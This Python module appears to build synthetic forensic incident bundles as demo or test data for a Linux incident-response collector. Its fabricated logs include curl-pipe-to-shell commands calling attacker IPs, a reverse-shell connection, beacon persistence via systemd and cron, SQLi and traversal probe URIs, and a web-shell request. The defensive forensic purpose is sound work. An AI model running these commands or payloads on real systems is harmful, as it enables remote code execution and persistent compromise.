"""Pre-seeded forensic bundles: INC-204 (basic trace) and INC-205 (noisy target-shop.com attack)."""

from __future__ import annotations

from typing import Any, Dict, List

from collector.witcher_collect import sha256_text, strip_static_web_lines


def build_demo_bundle() -> Dict[str, Any]:
    """Return a clean Linux + Nginx RCE -> pkexec -> root -> persistence incident bundle."""
    web_log = "\n".join([
        "101\t172.16.0.99 - - [23/Dec/2026:02:09:11 +0000] \"GET /wp-login.php HTTP/1.1\" 404 162",
        "102\t172.16.0.99 - - [23/Dec/2026:02:09:12 +0000] \"GET /.env HTTP/1.1\" 404 162",
        "412\t185.220.101.44 - - [23/Dec/2026:02:11:04 +0000] \"POST /cgi-bin/..%2f..%2fbin/sh?cmd=id HTTP/1.1\" 200 541",
    ])
    auth_log = "\n".join([
        "1840\t2026-12-23T02:10:00Z prod-linux-01 CRON[4700]: pam_unix(cron:session): session opened for user root",
        "1842\t2026-12-23T02:14:09Z prod-linux-01 pkexec[4905]: uid=33 euid=0 ruid=33",
        "1843\t2026-12-23T02:14:10Z prod-linux-01 pkexec[4905]: executing /bin/bash as root",
        "1844\t2026-12-23T02:14:10Z prod-linux-01 systemd[1]: session-84 opened for user root on pts/2",
    ])
    proc_out = "\n".join([
        "4701 1 0 root 02:10:00 S /usr/sbin/logrotate /etc/logrotate.conf",
        "4812 1 33 www-data 02:11:00 S nginx: worker process",
        "4821 4812 33 www-data 02:11:05 S /bin/sh -c curl -s http://185.220.101.44/x | bash",
    ])
    net_out = "tcp ESTAB 0 0 10.24.8.15:51204 185.220.101.44:4444 users:((\"bash\",pid=4821,fd=3))"
    pers_out = "\n".join([
        "UNIT:/etc/systemd/system/helper.service",
        "[Service]",
        "ExecStart=/tmp/.x --beacon 185.220.101.44:4444",
    ])
    anti_out = "/var/log/btmp|0|1797992162|1797992162"

    sections = {
        "WEB": f"FILE:/var/log/nginx/access.log\n{web_log}",
        "AUTH": auth_log,
        "PROC": proc_out,
        "NET": net_out,
        "PERSISTENCE": pers_out,
        "ANTIFORENSIC": anti_out,
    }
    manifest = {f"prod-linux-01:{k.lower()}": sha256_text(v) for k, v in sections.items()}

    return {
        "schema_version": "1.0",
        "collection_mode": "linux-ssh-zero-drop",
        "collected_at": "2026-12-23T02:16:05Z",
        "target_hosts": ["prod-linux-01"],
        "bytes_dropped_on_target": 0,
        "hosts": [{"host": "prod-linux-01", "sections": sections, "manifest": manifest}],
        "manifest": manifest,
    }


def build_target_shop_bundle() -> Dict[str, Any]:
    """Build a realistic 2,000+ line noisy web compromise bundle for target-shop.com."""
    raw_web: List[str] = []

    # 500 benign static asset hits (CSS/JS/PNG)
    for i in range(500):
        raw_web.append(
            f'203.0.113.{(i % 50) + 10} - - [23/Dec/2026:04:01:{i % 60:02d} +0000] "GET /assets/app.bundle.js?v=2 HTTP/1.1" 200 18420'
        )

    # 1,500 random internet bot 404 probes
    bot_paths = ["/wp-login.php", "/.env", "/phpmyadmin/index.php", "/xmlrpc.php", "/.git/config"]
    for i in range(1500):
        raw_web.append(
            f'45.155.205.{(i % 80) + 1} - - [23/Dec/2026:04:{10 + (i // 60) % 20:02d}:{i % 60:02d} +0000] "GET {bot_paths[i % len(bot_paths)]} HTTP/1.1" 404 162'
        )

    # 35 failed SQLi / LFI / upload probes from actual attacker IP 198.51.100.77
    probe_uris = [
        "/product?id=1%27or%201=1",
        "/api/search?q=union%20select%201,2,3",
        "/admin/../../etc/passwd",
        "/api/upload.php?test=1",
        "/vendor/phpunit/eval-stdin.php",
    ]
    for i in range(35):
        raw_web.append(
            f'198.51.100.77 - - [23/Dec/2026:04:32:{i % 60:02d} +0000] "GET {probe_uris[i % len(probe_uris)]} HTTP/1.1" 403 318'
        )

    # Successful upload exploit by 198.51.100.77
    raw_web.append(
        '198.51.100.77 - - [23/Dec/2026:04:34:12 +0000] "POST /api/upload.php HTTP/1.1" 200 842'
    )
    raw_web.append(
        '198.51.100.77 - - [23/Dec/2026:04:34:40 +0000] "GET /uploads/cache.php?cmd=id HTTP/1.1" 200 128'
    )

    filtered_web, stream_stats = strip_static_web_lines("\n".join(raw_web))

    auth_lines = [
        "201\t2026-12-23T04:35:05Z target-shop.com sudo[6101]: www-data : user NOT in sudoers ; TTY=pts/0 ; COMMAND=/usr/bin/cat /etc/shadow",
        "202\t2026-12-23T04:35:18Z target-shop.com sudo[6112]: www-data : user NOT in sudoers ; TTY=pts/0 ; COMMAND=/usr/bin/id",
        "203\t2026-12-23T04:35:31Z target-shop.com sudo[6124]: www-data : 3 incorrect password attempts ; TTY=pts/0",
        "210\t2026-12-23T04:36:14Z target-shop.com pkexec[6200]: uid=33 euid=0 ruid=33",
        "211\t2026-12-23T04:36:15Z target-shop.com pkexec[6200]: executing /bin/bash as root",
    ]
    history_lines = [
        "HIST:/var/www/.bash_history",
        "1\twhoami",
        "2\tid",
        "3\tuname -a",
        "4\tsudo -l",
        "5\tcat /etc/passwd",
    ]
    webroot_out = "2026-12-23T04:34:12Z|2410|/var/www/target-shop/uploads/cache.php"
    pers_out = "UNIT:/etc/cron.d/shop-sync\n* * * * * root curl -s http://198.51.100.77/beacon | sh"

    sections = {
        "WEB": f"FILE:/var/log/nginx/access.log\n{filtered_web}",
        "AUTH": "\n".join(auth_lines),
        "WEBROOT": webroot_out,
        "HISTORY": "\n".join(history_lines),
        "PERSISTENCE": pers_out,
    }
    manifest = {f"target-shop.com:{k.lower()}": sha256_text(v) for k, v in sections.items()}

    return {
        "schema_version": "1.0",
        "collection_mode": "linux-ssh-zero-drop",
        "collected_at": "2026-12-23T04:40:00Z",
        "target_hosts": ["target-shop.com"],
        "case_hint": "target-shop.com cache.php upload",
        "stream_stats": stream_stats,
        "bytes_dropped_on_target": 0,
        "hosts": [{"host": "target-shop.com", "sections": sections, "manifest": manifest}],
        "manifest": manifest,
    }
